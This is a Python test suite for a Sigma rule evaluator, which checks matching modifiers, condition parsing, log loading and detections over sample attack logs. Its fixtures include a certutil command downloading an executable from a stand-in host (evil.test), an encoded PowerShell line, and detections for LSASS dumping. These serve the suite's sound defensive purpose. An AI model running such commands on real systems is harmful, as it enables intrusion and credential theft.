"""Comprehensive test suite for the Lightweight Sigma Rule Evaluator."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from sigma_eval.cli import main as cli_main
from sigma_eval.condition import ConditionSyntaxError, evaluate_condition, validate_condition
from sigma_eval.engine import SigmaEngine
from sigma_eval.loaders import iter_json_events, normalize_event, parse_evtx_xml
from sigma_eval.modifiers import match_field_values
from sigma_eval.parser import RuleParseError, parse_rule_yaml, validate_rules_path
from sigma_eval.reporters import format_csv, format_json, format_markdown, format_terminal

PROJECT_ROOT = Path(__file__).resolve().parent.parent
RULES_DIR = PROJECT_ROOT / "rules"
SAMPLE_LOGS_DIR = PROJECT_ROOT / "sample_logs"


class TestModifiers:
    def test_default_exact_and_wildcards(self) -> None:
        assert match_field_values("PowerShell.exe", "powershell.exe", [])
        assert match_field_values("C:\\Windows\\System32\\cmd.exe", "*\\cmd.exe", [])
        assert match_field_values("svchost.exe", "svc?ost.exe", [])
        assert not match_field_values("cmd.exe", "powershell.exe", [])

    def test_contains_startswith_endswith_and_cased(self) -> None:
        assert match_field_values("whoami /all", "WHOAMI", ["contains"])
        assert not match_field_values("whoami /all", "WHOAMI", ["contains", "cased"])
        assert match_field_values("C:\\Windows\\cmd.exe", "c:\\windows\\", ["startswith"])
        assert match_field_values("C:\\Windows\\cmd.exe", "\\cmd.exe", ["endswith"])

    def test_all_modifier(self) -> None:
        cmd = "certutil.exe -urlcache -split -f http://example.com/a.exe"
        assert match_field_values(cmd, ["urlcache", "http"], ["contains", "all"])
        assert not match_field_values(cmd, ["urlcache", "https"], ["contains", "all"])

    def test_regex_modifier(self) -> None:
        assert match_field_values("powershell -e JABhAD0AMQA=", r"-e(nc)?\s+[A-Za-z0-9+/=]{8,}", ["re"])
        assert not match_field_values("powershell Get-Process", r"-e(nc)?\s+[A-Za-z0-9+/=]{8,}", ["re"])

    def test_cidr_modifier(self) -> None:
        assert match_field_values("192.168.10.5", "192.168.0.0/16", ["cidr"])
        assert not match_field_values("203.0.113.5", "192.168.0.0/16", ["cidr"])

    def test_base64_and_base64offset(self) -> None:
        # "hello" -> "aGVsbG8="
        assert match_field_values("payload aGVsbG8= end", "hello", ["base64", "contains"])
        assert match_field_values("xxaGVsbG8=yy", "hello", ["base64offset"])

    def test_windash_modifier(self) -> None:
        assert match_field_values("schtasks /create /tn Test", " -create ", ["contains", "windash"])
        assert match_field_values("schtasks -create -tn Test", " /create ", ["contains", "windash"])

    def test_numeric_and_exists_modifiers(self) -> None:
        assert match_field_values(4444, 4444, ["gte"])
        assert match_field_values(8080, 4444, ["gt"])
        assert match_field_values(443, 1024, ["lt"])
        assert match_field_values(None, False, ["exists"], field_exists=False)
        assert match_field_values("abc", True, ["exists"], field_exists=True)


class TestConditionParser:
    def test_boolean_precedence_and_parentheses(self) -> None:
        vals = {"sel_a": True, "sel_b": False, "filter_x": True}
        matched, hits = evaluate_condition(
            "(sel_a or sel_b) and not filter_x",
            list(vals.keys()),
            vals.__getitem__,
        )
        assert matched is False
        assert "sel_a" in hits

    def test_quantifiers(self) -> None:
        vals = {"selection_1": False, "selection_2": True, "filter_1": False}
        matched, hits = evaluate_condition(
            "1 of selection_* and not 1 of filter_*",
            list(vals.keys()),
            vals.__getitem__,
        )
        assert matched is True
        assert hits == ["selection_2"]

        matched_all, _ = evaluate_condition("all of them", list(vals.keys()), vals.__getitem__)
        assert matched_all is False

    def test_invalid_condition_raises(self) -> None:
        with pytest.raises(ConditionSyntaxError):
            validate_condition("selection_missing", ["selection_1"])
        with pytest.raises(ConditionSyntaxError):
            validate_condition("selection_1 | count() > 5", ["selection_1"])


class TestLoadersAndParser:
    def test_nested_event_normalization(self) -> None:
        raw = {
            "Event": {
                "System": {"EventID": 1, "Computer": "HOST01"},
                "EventData": {"Image": "C:\\Windows\\System32\\whoami.exe"},
            }
        }
        norm = normalize_event(raw)
        assert norm["EventID"] == 1
        assert norm["Image"] == "C:\\Windows\\System32\\whoami.exe"

    def test_evtx_xml_parsing(self) -> None:
        xml = """
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System>
            <Provider Name="Microsoft-Windows-Sysmon" />
            <EventID>1</EventID>
            <TimeCreated SystemTime="2026-12-08T14:00:00.000Z" />
            <Computer>WKSTN-01</Computer>
          </System>
          <EventData>
            <Data Name="Image">C:\\Windows\\System32\\certutil.exe</Data>
            <Data Name="CommandLine">certutil -urlcache -f http://evil.test/x.exe</Data>
          </EventData>
        </Event>
        """
        event = parse_evtx_xml(xml)
        assert event["EventID"] == 1
        assert event["Provider"] == "Microsoft-Windows-Sysmon"
        assert event["Image"].endswith("certutil.exe")

    def test_parse_invalid_rule_raises(self) -> None:
        with pytest.raises(RuleParseError):
            parse_rule_yaml("title: Broken Rule\ndetection:\n  sel: {}\n")


class TestEndToEndSamples:
    def test_validate_starter_rules(self) -> None:
        report = validate_rules_path(RULES_DIR)
        assert report.ok is True
        assert report.rules_valid == 6

    def test_scan_sample_sysmon_logs(self) -> None:
        engine = SigmaEngine.from_path(RULES_DIR, category="process_creation")
        events = list(iter_json_events(SAMPLE_LOGS_DIR / "sysmon_process_creation.jsonl"))
        summary = engine.evaluate_stream(events, source_file="sysmon_process_creation.jsonl")

        assert summary.events_scanned == 7
        # Events 1..5 are attacks; Event 0 (chrome) and Event 6 (devenv parent filter) should NOT fire
        assert summary.match_count == 5
        titles = {m.rule.title for m in summary.matches}
        assert "Suspicious Encoded PowerShell Command Line" in titles
        assert "Certutil.exe Suspicious File Download (LOLBin)" in titles
        assert "LSASS Memory Dump via Comsvcs.dll MiniDump" in titles
        assert "Suspicious Whoami Execution from Web or Office Parent" in titles
        assert "Suspicious Scheduled Task Creation via Schtasks" in titles

    def test_scan_sample_network_logs(self) -> None:
        engine = SigmaEngine.from_path(RULES_DIR, category="network_connection")
        events = list(iter_json_events(SAMPLE_LOGS_DIR / "network_events.json"))
        summary = engine.evaluate_stream(events, source_file="network_events.json")

        assert summary.events_scanned == 3
        assert summary.match_count == 1
        assert summary.matches[0].event["DestinationIp"] == "203.0.113.77"

    def test_reporters_and_cli(self, tmp_path: Path) -> None:
        engine = SigmaEngine.from_path(RULES_DIR, category="process_creation")
        summary = engine.evaluate_stream(
            iter_json_events(SAMPLE_LOGS_DIR / "sysmon_process_creation.jsonl")
        )
        assert "Sigma Evaluation Summary" in format_terminal(summary)
        parsed_json = json.loads(format_json(summary))
        assert parsed_json["summary"]["match_count"] == 5
        assert "rule_title" in format_csv(summary)
        assert "# Sigma Detection Triage Report" in format_markdown(summary)

        out_file = tmp_path / "alerts.json"
        exit_code = cli_main(
            [
                "scan",
                "--rules",
                str(RULES_DIR),
                "--logs",
                str(SAMPLE_LOGS_DIR / "sysmon_process_creation.jsonl"),
                "--category",
                "process_creation",
                "--format",
                "json",
                "--output",
                str(out_file),
                "--fail-on-match",
            ]
        )
        assert exit_code == 2
        assert out_file.exists()
